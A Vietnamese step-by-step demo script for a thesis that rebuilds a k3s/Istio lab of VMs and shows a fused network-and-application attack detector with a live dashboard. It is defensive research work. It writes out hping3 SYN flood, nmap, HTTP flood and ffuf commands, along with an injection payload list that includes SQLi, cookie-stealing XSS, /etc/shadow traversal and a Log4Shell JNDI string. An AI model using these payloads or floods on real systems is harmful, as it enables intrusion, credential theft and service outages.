# Demo phát hiện tấn công đa góc nhìn trên cụm clab (kịch bản quay video + chụp evidence)

Tài liệu này là **kịch bản demo từng bước** để quay video cho giáo viên hướng dẫn và chụp ảnh bằng
chứng cho khóa luận. Giả định: bạn demo **trên chính máy này nhưng vừa reset (khởi động lại) máy**, nên
4 VM đang **tắt**, ssh-agent đã mất, và các luật firewall cho mạng `clab` đã bị xoá.

Hạ tầng (đã dựng ở Phase 2):

| VM | IP | Vai trò |
| --- | --- | --- |
| `clab-gateway` | `10.10.0.10` | k3s **server** (control-plane) + Istio ingress (NodePort) |
| `clab-node1` | `10.10.0.11` | k3s **agent** (worker) — chạy một phần service |
| `clab-node2` | `10.10.0.12` | k3s **agent** (worker) — chạy phần còn lại |
| `clab-attacker` | `10.10.0.50` | máy tấn công (IP nguồn đã biết) — nmap/hping3/wrk/ffuf |

Detector chạy **trên máy host** (không phải trong VM). Mọi lệnh bên dưới chạy từ thư mục
`.../microservices-thesis/ai-model` trừ khi ghi chú khác.

> Mẹo quay video: mỗi "Terminal N" là một cửa sổ/tab terminal riêng. Khi tấn công, bố trí màn hình để
> thấy đồng thời **Terminal 2 (log detector)** và **trình duyệt dashboard (Terminal 4)** — cảnh báo bật
> lên ở cả hai theo thời gian thực. Bản đồ cửa sổ: T1 host · T2 log detector · T3 máy tấn công ·
> T4 dashboard · A–D = ssh vào từng VM (Bước 1).

---

## Bước 00 — Dựng lại hạ tầng sau khi reset máy (Terminal 1)

### 00.1 Nạp SSH key (rất quan trọng)

Các script dùng `ssh`/`scp` vào VM bằng key `~/.ssh/id_ed25519`. Key này **có passphrase** — và
**passphrase của key KHÁC với mật khẩu đăng nhập máy**. Sau khi reset, ssh-agent đã mất nên phải nạp lại
**một lần** (nếu không, mỗi lần script ssh sẽ hỏi lại passphrase hàng chục lần):

```bash
eval "$(ssh-agent -s)"
ssh-add ~/.ssh/id_ed25519        # nhập passphrase của key 1 lần
```

> Nếu một lệnh ssh thủ công hỏi `Are you sure you want to continue connecting?`, đó là xác thực
> host-key (bình thường ở lần đầu). Dùng cờ `-o StrictHostKeyChecking=accept-new` để tự chấp nhận, đỡ
> phải gõ `yes` khi đang quay.

### 00.2 Bật lại cụm bằng 1 lệnh

```bash
cd .../microservices-thesis/ai-model
./vm/clab_up.sh
```

`clab_up.sh` làm nhiệm vụ: **bật lại mạng `clab` → mở lại firewall host cho dải `10.10.0.0/24` → khởi
động 4 VM đã provision → chờ API k3s (`10.10.0.10:6443`), 3 node `Ready` và pod `frontend` chạy → in ra
URL ingress**. (Cần `sudo` 1 lần để sửa firewall; k3s + Istio + app đã cài sẵn trên đĩa VM nên tự hồi
phục sau ~1–2 phút, không phải cài lại.)

Kết thúc sẽ thấy dòng kiểu: `clab is UP. Ingress: http://10.10.0.10:31889/`.

### 00.3 Trỏ kubectl vào cụm + kiểm tra

```bash
export KUBECONFIG=$PWD/vm/clab-kubeconfig.yaml
kubectl get nodes -o wide                      # kỳ vọng: clab-gateway, clab-node1, clab-node2 = Ready
```

> ⚠️ **Phải chạy dòng `export` TRƯỚC khi gõ `kubectl` trần.** `clab_up.sh` đặt `KUBECONFIG` bên trong
> riêng nó nên không lưu vào shell của bạn; thiếu `export`, `kubectl` dùng config mặc định và báo
> `no server found for cluster "minikube"`. Lưu ý: **mỗi terminal mới** muốn gõ `kubectl` trực tiếp đều
> phải `export` một lần. Các **script `.sh`** (`capture_and_detect.sh`, `attack_from_clab.sh`,
> `deploy_istio_app.sh`) **tự lo `KUBECONFIG`**, không cần export.
>
> 🐚 **Nếu đã `export` mà vẫn báo `minikube`:** zsh đang có alias/function `kubectl` (thường là
> `minikube kubectl --`) che binary thật và bỏ qua `KUBECONFIG` — đó là lý do chạy script `.sh` (bash)
> thì được còn gõ tay trong zsh thì không. Kiểm tra `type kubectl`; tạm thời dùng `command kubectl …`,
> hoặc gỡ hẳn: `unalias kubectl` + xoá dòng tương ứng trong `~/.zshrc`.

### 00.3b Bật giữ IP nguồn thật cho ingress (BẮT BUỘC để fusion ghép được L7)

NodePort mặc định **SNAT** nguồn → log L7 của Istio thấy client là IP pod `10.42.x.x`, **lệch** với IP
thật `10.10.0.50` mà view L3/4 (tcpdump trên bridge) thấy → hai view không chung khoá `(client, window)`
nên **L7 luôn = 0 trên bucket tấn công**. Bật `externalTrafficPolicy: Local` để ingress giữ IP thật:

```bash
kubectl -n istio-system patch svc istio-ingressgateway -p '{"spec":{"externalTrafficPolicy":"Local"}}'
kubectl -n istio-system get svc istio-ingressgateway -o jsonpath='{.spec.externalTrafficPolicy}{"\n"}'  # -> Local
```

> `deploy_istio_app.sh` nay đã tự đặt sẵn; mục này chỉ cần nếu cụm được deploy trước bản vá. Sau khi bật,
> **phải tấn công qua IP gateway `10.10.0.10`** (pod ingress ghim trên gateway) — đừng nhắm IP worker,
> worker không có endpoint ingress cục bộ nên với `Local` sẽ không nhận.

### 00.4 (Chạy 1 lần) đảm bảo công cụ trên máy tấn công

Máy tấn công được tạo lúc DNS còn lỗi nên **có thể chưa cài được công cụ**. Giờ firewall đã mở, cài lại
(lệnh idempotent — có rồi thì bỏ qua):

```bash
ssh -o StrictHostKeyChecking=accept-new ubuntu@10.10.0.50 \
  'sudo apt-get update -qq && sudo apt-get install -y nmap hping3 slowhttptest curl >/dev/null; \
   which ffuf >/dev/null || (curl -fsSL -o /tmp/ffuf.tgz https://github.com/ffuf/ffuf/releases/download/v2.1.0/ffuf_2.1.0_linux_amd64.tar.gz && sudo tar -xzf /tmp/ffuf.tgz -C /usr/local/bin ffuf && sudo chmod +x /usr/local/bin/ffuf); \
   echo "---"; which nmap hping3 slowhttptest ffuf'
```

Tạo file payload `inj.txt` (máy tấn công có thể thiếu, và `/home/ubuntu` có thể thuộc root → ghi qua
`sudo`), rồi copy script tấn công **chạy-tại-chỗ** `attack_local.sh` sang VM:

```bash
# payload injection — PLAINTEXT (bắn vào query string; pre-encoded sẽ bị mã hoá 2 lần → model L7 bỏ lỡ):
ssh ubuntu@10.10.0.50 'sudo tee /home/ubuntu/inj.txt >/dev/null && sudo chown ubuntu:ubuntu /home/ubuntu/inj.txt && wc -l /home/ubuntu/inj.txt' <<'EOF'
1' OR '1'='1
' OR 1=1--
1 UNION SELECT username,password FROM users--
' UNION SELECT NULL,version()--
<script>alert(document.cookie)</script>
"><img src=x onerror=alert(1)>
<svg/onload=alert(1)>
../../../../etc/passwd
../../../../../../etc/shadow
${jndi:ldap://attacker/a}
EOF

# script tấn công chạy TRỰC TIẾP trên VM (tự chứa payload, không cần inj.txt) — xem Bước 3:
scp vm/attack_local.sh ubuntu@10.10.0.50:/tmp/attack_local.sh
ssh ubuntu@10.10.0.50 'sudo mv /tmp/attack_local.sh /home/ubuntu/ && sudo chown ubuntu:ubuntu /home/ubuntu/attack_local.sh && chmod +x /home/ubuntu/attack_local.sh'
```

### Các script `.sh` liên quan (giải thích tổng quan)

| Script | Nhiệm vụ |
| --- | --- |
| `vm/clab_up.sh` | **Bật lại** 4 VM đã có sau khi reset + mở firewall + chờ cụm sẵn sàng (dùng cho demo). |
| `vm/phase2_up.sh` | **Dựng mới từ đầu**: tạo mạng `clab` + 4 VM + cài k3s qua cloud-init + lấy kubeconfig. |
| `vm/clab_recover.sh` | **Cứu hộ**: mở firewall + cài k3s tại chỗ cho VM đã bật nhưng thiếu k3s. |
| `vm/deploy_istio_app.sh` | Cài Istio (bật log JSON) + deploy Online Boutique, **chia đều 2 worker**; `--trim` tắt bớt service luồng thanh toán để nhẹ RAM. |
| `vm/capture_and_detect.sh` | **Detector trên host**: tcpdump `virbr-clab`→Argus (L3/4) + stream log Istio (L7) → `live_detect_fused.py --watch`. |
| `vm/attack_from_clab.sh` | Điều khiển từ **host** (ssh vào máy tấn công) chạy bộ tấn công L3/4 + L7 nhắm vào ingress. |
| `vm/attack_local.sh` | Bản chạy **trực tiếp trên máy tấn công** (không ssh, tự chứa payload); `--all`/`--l34`/`--l7`/`--only`. |

> **Nếu VM đã bị xoá hẳn** (không chỉ tắt), xem [Phụ lục A](#phụ-lục-a--dựng-lại-hoàn-toàn-từ-số-0).

---

## Bước 1 — Liệt kê VM và service bên trong từng VM

### 1.1 Từ host: liệt kê VM đang chạy (Terminal 1)

```bash
virsh -c qemu:///system list
```

Kỳ vọng thấy 4 domain `running`: `clab-gateway`, `clab-node1`, `clab-node2`, `clab-attacker`.

### 1.2 Mở **Terminal mới cho từng VM** và xem service đang chạy bên trong

**Terminal A — gateway (control-plane):**

```bash
ssh -o StrictHostKeyChecking=accept-new ubuntu@10.10.0.10
# trong VM:
sudo systemctl status k3s --no-pager | head -5
sudo k3s kubectl get pods -A -o wide --field-selector spec.nodeName=clab-gateway
```

**Terminal B — node1 (worker):**

```bash
ssh -o StrictHostKeyChecking=accept-new ubuntu@10.10.0.11
# trong VM: liệt kê container (app + sidecar istio-proxy) đang chạy trên node này
sudo crictl ps
```

**Terminal C — node2 (worker):**

```bash
ssh -o StrictHostKeyChecking=accept-new ubuntu@10.10.0.12
sudo crictl ps
```

> Góc nhìn tổng từ host (một màn hình thấy app chia đều 2 worker) — tiện để chụp evidence:
>
> ```bash
> export KUBECONFIG=$PWD/vm/clab-kubeconfig.yaml   # nếu terminal này chưa export
> kubectl get pods -n default -o wide --sort-by=.spec.nodeName
> ```

**Terminal D — máy tấn công:**

```bash
ssh -o StrictHostKeyChecking=accept-new ubuntu@10.10.0.50
# trong VM: xác nhận công cụ tấn công đã sẵn sàng
which nmap hping3 slowhttptest ffuf
```

---

## Bước 2 — Mở live detection: **terminal (Terminal 2) + dashboard (Terminal 4)**

Theo dõi song song hai dạng cho video: **log dạng chữ** trong terminal và **dashboard trực quan** trên
trình duyệt. Cả hai dùng chung một nguồn — `capture_and_detect.sh` vừa in ra terminal, vừa ghi feed
`clab-run/fused_feed.jsonl` cho dashboard đọc.

**Terminal 2 — detector (log chữ):**

```bash
cd .../microservices-thesis/ai-model
# điều kiện cần trên HOST (1 lần): tcpdump để bắt L3/4; docker để chạy Argus
command -v tcpdump >/dev/null || sudo pacman -S --needed tcpdump
export KUBECONFIG=$PWD/vm/clab-kubeconfig.yaml
./vm/capture_and_detect.sh          # thêm --device cpu nếu CUDA báo lỗi
```

> Lần chạy ĐẦU: script tự `docker build` image Argus `flowtools:local` (~1–2 phút, cần internet) trước
> khi bắt đầu — chờ dòng `==> building flowtools:local (Argus) ...` xong là nó chạy tiếp.
Script bắt **cả 2 góc nhìn ngay trên host**: gói tin L3/4 trên cầu `virbr-clab` (→ Argus → netflow) và
log truy cập JSON của Istio (ingress + sidecar frontend) cho L7, rồi hợp nhất bằng `live_detect_fused.py`
(luật **OR**: cảnh báo nếu một trong hai view vượt ngưỡng của chính nó). Mỗi chu kỳ in một dòng dạng:

```
[..Z] N (client,60s) buckets | 0 fused alerts (0.0%)
```

> **`live_detect_fused.py` làm gì** (lõi phát hiện, `capture_and_detect.sh` chỉ lo bắt dữ liệu rồi gọi
> nó ở chế độ `--watch`): nạp **hai model GAT đã train riêng** — `model_l34.pt` chấm netflow (view L3/4,
> từ pcap→Argus) và `model_l7.pt` chấm request (view L7, từ log Istio) — rồi **gom điểm hai view theo
> cùng khoá `(client-IP, cửa sổ 60s)`** và **hợp nhất** thành một xác suất `p_fused` cho mỗi bucket
> (mặc định luật **OR**: báo khi *một* view tự vượt ngưỡng; nếu có `model_fused.pkl` thì dùng stacker
> logistic đã train — xem [Phụ lục B](#phụ-lục-b--train-stacker-thật-fusion-có-trọng-số-thay-luật-or)).
> Mỗi `--interval` nó chỉ đọc **phần pcap/log mới xoay vòng**, chấm, in dòng tóm tắt trên, ghi cảnh báo
> ra `clab-run/fused_alerts.csv` và cập nhật feed `clab-run/fused_feed.jsonl` cho dashboard. Đây chính là
> hiện thực của Method C (hợp nhất đa góc nhìn) chạy **trực tiếp (live)**.

**Terminal 4 — dashboard (trực quan):** mở một terminal mới, chạy dashboard đọc feed trên (chỉ dùng thư
viện chuẩn, không cài thêm), rồi mở trình duyệt vào `http://127.0.0.1:8080`:

```bash
cd .../microservices-thesis/ai-model
./live_dashboard.py --feed clab-run/fused_feed.jsonl        # http://127.0.0.1:8080
# xem từ máy khác:  ./live_dashboard.py --feed clab-run/fused_feed.jsonl --host 0.0.0.0 --port 8080
```

Trang tự refresh mỗi 2s, gồm: **4 ô thống kê** (bucket theo dõi / cảnh báo / máy tấn công / thời điểm —
ô cảnh báo & máy tấn công **chuyển đỏ** khi > 0); **bảng "Theo máy (client)"** với thanh **L3/4 (xanh
dương) · L7 (cam) · Fused (xanh lá → đỏ khi cảnh báo)** = "trọng số đánh giá tấn công"; **bảng "Bucket
gần nhất"** tô đỏ dòng cảnh báo.

Cứ **để chạy ~1 phút trước khi tấn công**: chỉ có traffic bình thường của `loadgenerator` nên terminal
báo ~**0 alert** và mọi thanh trên dashboard đều thấp → đây là **baseline**.

👉 **Chụp ảnh evidence #1: baseline yên tĩnh — cả terminal (0 alert) lẫn dashboard (thanh thấp).**

---

## Bước 3 — Vào máy tấn công và tấn công cụm (Terminal 3)

Lấy NodePort ingress (thường `31889`) để chắc chắn đúng cổng:

```bash
export KUBECONFIG=$PWD/vm/clab-kubeconfig.yaml
kubectl -n istio-system get svc istio-ingressgateway -o jsonpath='{.spec.ports[?(@.name=="http2")].nodePort}{"\n"}'
```

Xem IP máy tấn công (IP nguồn "đã biết" dùng để gán nhãn):

```bash
ssh -o StrictHostKeyChecking=accept-new ubuntu@10.10.0.50 'hostname; ip -br addr show | grep 10.10.0'
# hoặc từ host: virsh -c qemu:///system domifaddr clab-attacker
```

> 💡 **Cách khuyến nghị cho video — chạy TRỰC TIẾP trên máy tấn công** bằng `attack_local.sh` (đã copy ở
> Bước 00.4, tự chứa payload, không cần `inj.txt`). Vào VM rồi một lệnh là xong:
> ```bash
> ssh ubuntu@10.10.0.50          # nếu prompt đã là ubuntu@clab-attacker:~$ thì BỎ QUA dòng này
> ./attack_local.sh --all        # L3/4 rồi L7 -> bucket 10.10.0.50 sáng CẢ hai view
> # hoặc tách: ./attack_local.sh --l34    |    ./attack_local.sh --l7    |    ./attack_local.sh --only injection
> ```
> Các mục 3.1 / 3.2 dưới đây là cách gọi từ host (`attack_from_clab.sh`) hoặc lệnh thô — nếu muốn tách từng kiểu.

### 3.1 Tấn công L3/4 (1 lần)

Cách gọn (từ host, script tự ssh vào máy tấn công, tự lấy NodePort):

```bash
./vm/attack_from_clab.sh --l34
```

Hoặc lệnh thô chạy **ngay trong VM tấn công** để quay cận cảnh (SYN flood + quét cổng tới gateway):

```bash
ssh ubuntu@10.10.0.50
# trong VM:
sudo timeout 30 hping3 -S -p 31889 --flood 10.10.0.10
sudo nmap -sS -Pn -T4 -p 1-1024,31889 10.10.0.10
```

### 3.2 Tấn công L7 (1 lần)

Cách gọn:

```bash
./vm/attack_from_clab.sh --l7
```

Hoặc lệnh thô trong VM tấn công (HTTP flood + fuzzing đường dẫn + thử SQLi/traversal trên path):

```bash
timeout 30 sh -c 'while :; do curl -s -o /dev/null -A atk-http_flood http://10.10.0.10:31889/; done'
ffuf -s -w /home/ubuntu/fuzz.txt -u http://10.10.0.10:31889/FUZZ -H 'User-Agent: atk-fuzzing' -maxtime 30
# injection PHẢI bắn payload vào QUERY STRING (/search?q=…): model L7 (CSIC-2010) chỉ bắt payload ở query,
# BỎ QUA payload nằm trong path segment như /product/<payload> (điểm ~0). -G --data-urlencode mã hoá đúng 1 lần.
while read p; do curl -s -o /dev/null -A atk-injection -G --data-urlencode "q=$p" "http://10.10.0.10:31889/search"; done < /home/ubuntu/inj.txt
```

---

## Bước 4 — Quan sát hành vi tấn công trên live detection (terminal **và** dashboard)

Trong vòng ~1 chu kỳ (~15s) sau khi tấn công, cả hai màn hình đều phản ứng cho `client=10.10.0.50`.

**Trên Terminal 2 (log chữ):**

```
[..Z] M (client,60s) buckets | K fused alerts (..%)
    ALERT client=10.10.0.50 win=.. p_fused=0.98 class=syn_flood L3/4=0.97 L7=0.12
    ALERT client=10.10.0.50 win=.. p_fused=0.95 class=http_flood L3/4=0.10 L7=0.93
```

**Trên Terminal 4 (dashboard):** ô "Cảnh báo" và "Máy tấn công" **chuyển đỏ**; hàng `10.10.0.50` trong
bảng *Theo máy* nhảy lên đầu với thanh vọt cao — **tấn công L3/4 → thanh L3/4 (xanh dương) cao**, **tấn
công L7 → thanh L7 (cam) cao**, và thanh **Fused chuyển đỏ**; các bucket mới ở bảng dưới tô nền đỏ.
Bảng *Theo máy* **giữ đỉnh phiên** (max của mỗi client từ lúc bật feed) nên khi chạy `--all`, thanh
**L3/4 và L7 của `10.10.0.50` cùng ở đỉnh và ở lại** — đỉnh L7 không bị hàng loạt bucket L3/4 của flood
chôn mất. Đỉnh reset khi bạn xoá feed (`clab-run/fused_feed.jsonl`) rồi restart dashboard.

- `L3/4` là xác suất từ view mạng (flood/scan), `L7` từ view tầng ứng dụng (flood/fuzzing/injection).
  Tấn công L3/4 đẩy `L3/4` cao, tấn công L7 đẩy `L7` cao → minh hoạ rõ **giá trị của hợp nhất đa góc nhìn**
  (một view bỏ lỡ thì view kia vẫn bắt).

Evidence cũng được ghi ra CSV:

```bash
column -s, -t < clab-run/fused_alerts.csv | less -S
```

👉 **Chụp ảnh evidence #2: cảnh báo bật lên khi tấn công — đặt terminal + dashboard cạnh nhau**, và
**#3: bảng `fused_alerts.csv`.**

Dừng detector: `Ctrl-C` ở Terminal 2 (tự dọn tcpdump + stream log); `Ctrl-C` ở Terminal 4 để dừng dashboard.

---

## Checklist ảnh cho khóa luận

1. `kubectl get nodes -o wide` — 3 node `Ready` (cụm 2 máy + gateway).
2. `kubectl get pods -o wide --sort-by=.spec.nodeName` — service **chia đều** clab-node1/clab-node2.
3. Detector **baseline 0 alert** (trước tấn công).
4. Detector **bật cảnh báo** cho `10.10.0.50` khi tấn công (thấy cả dòng L3/4 và L7).
5. Bảng `clab-run/fused_alerts.csv`.
6. Dashboard live detection (`http://127.0.0.1:8080`) — baseline vs lúc tấn công (thanh L3/4 + L7 + Fused).

---

## Phụ lục A — dựng lại hoàn toàn từ số 0

Chỉ dùng khi 4 VM đã bị **xoá** (không chỉ tắt):

```bash
eval "$(ssh-agent -s)"; ssh-add ~/.ssh/id_ed25519
./vm/phase2_up.sh                         # tạo mạng + 4 VM + cài k3s (có thể ~15–20 phút)
# nếu k3s chưa lên do mạng (hiếm, đã tự mở firewall): ./vm/clab_recover.sh
export KUBECONFIG=$PWD/vm/clab-kubeconfig.yaml
kubectl get nodes -o wide                 # chờ 3 Ready
./vm/deploy_istio_app.sh --trim           # cài Istio + deploy app chia đều 2 worker
```

Sau đó tiếp tục từ Bước 1.

---

## Phụ lục B — train stacker thật (fusion có trọng số, thay luật OR)

Mặc định detector hợp nhất bằng **luật OR** (báo khi *một* view tự vượt ngưỡng). Stacker logistic **cộng
được** tín hiệu L3/4 + L7 **dưới ngưỡng** thành một cảnh báo (vd L3/4=0.62 + L7 vừa phải) — cho ra *trọng
số đánh giá* có ý nghĩa. Cần **2 phiên capture có nhãn** rồi `fuse.py --save-fusion`.

> ⚠️ **model_l34.pt gốc được train trên cụm minikube cũ → mù với flow clab** (floods clab là flow 1–2
> gói tí xíu qua libvirt bridge; L3/4-only F1≈0). Phải **train lại model_l34 trên netflows clab** thì fusion
> mới có giá trị. Sau khi train lại: L3/4 F1≈0.83–1.0, fused stack F1≈0.87, ROC-AUC≈0.99.

```bash
export KUBECONFIG=$PWD/vm/clab-kubeconfig.yaml      # + ssh-agent đã nạp, Bước 00.3b đã bật Local

# 1) bắt 3 phiên có nhãn (mỗi phiên tự: tcpdump + stream log Istio + chạy lịch tấn công từ 10.10.0.50,
#    ghi mốc thời gian -> labels.csv, rồi build netflows.csv + requests.csv). ~6 phút/phiên.
./vm/clab_fusion_capture.sh --split train
./vm/clab_fusion_capture.sh --split val
./vm/clab_fusion_capture.sh --split test

# 2) TRAIN LẠI model L3/4 trên netflows clab (sao lưu model minikube -> model_l34_minikube.pt)
./vm/clab_retrain_l34.sh                            # test F1≈1.0, bắt syn_flood/udp_flood/port_scan

# 3) fit stacker trên val, báo cáo trên test, lưu model_fused.pkl (giờ cả 2 view đều mạnh)
./vm/clab_fusion_train.sh                           # xem ab_results/fusion_metrics.md + fusion.png

# 4) phục vụ: detector tự nạp model_l34.pt (clab) + model_fused.pkl -> Fused = stacker đã train
./vm/capture_and_detect.sh
```

| Script | Nhiệm vụ |
| --- | --- |
| `vm/clab_fusion_capture.sh` | Bắt **1 phiên có nhãn** (`--split train|val|test`): capture 2 view + tự chạy lịch tấn công có mốc thời gian → `session_<split>_<UTC>/dataset/{netflows,requests}.csv`. |
| `vm/clab_retrain_l34.sh` | **Train lại model L3/4** trên netflows clab (train/val/test) → `model_l34.pt` (sao lưu gốc → `model_l34_minikube.pt`). |
| `vm/clab_fusion_train.sh` | Chọn phiên val+test mới nhất → `l7/fuse.py --save-fusion` → `model_fused.pkl` + bảng so sánh OR/mean/stack. |

> Gán nhãn tự động: L7 theo **user-agent `atk-<type>`** (chính xác theo request), L3/4 netflows theo
> **IP nguồn `10.10.0.50` + cửa sổ thời gian**. Cửa sổ benign = các khoảng `--gap` (chỉ loadgenerator chạy).
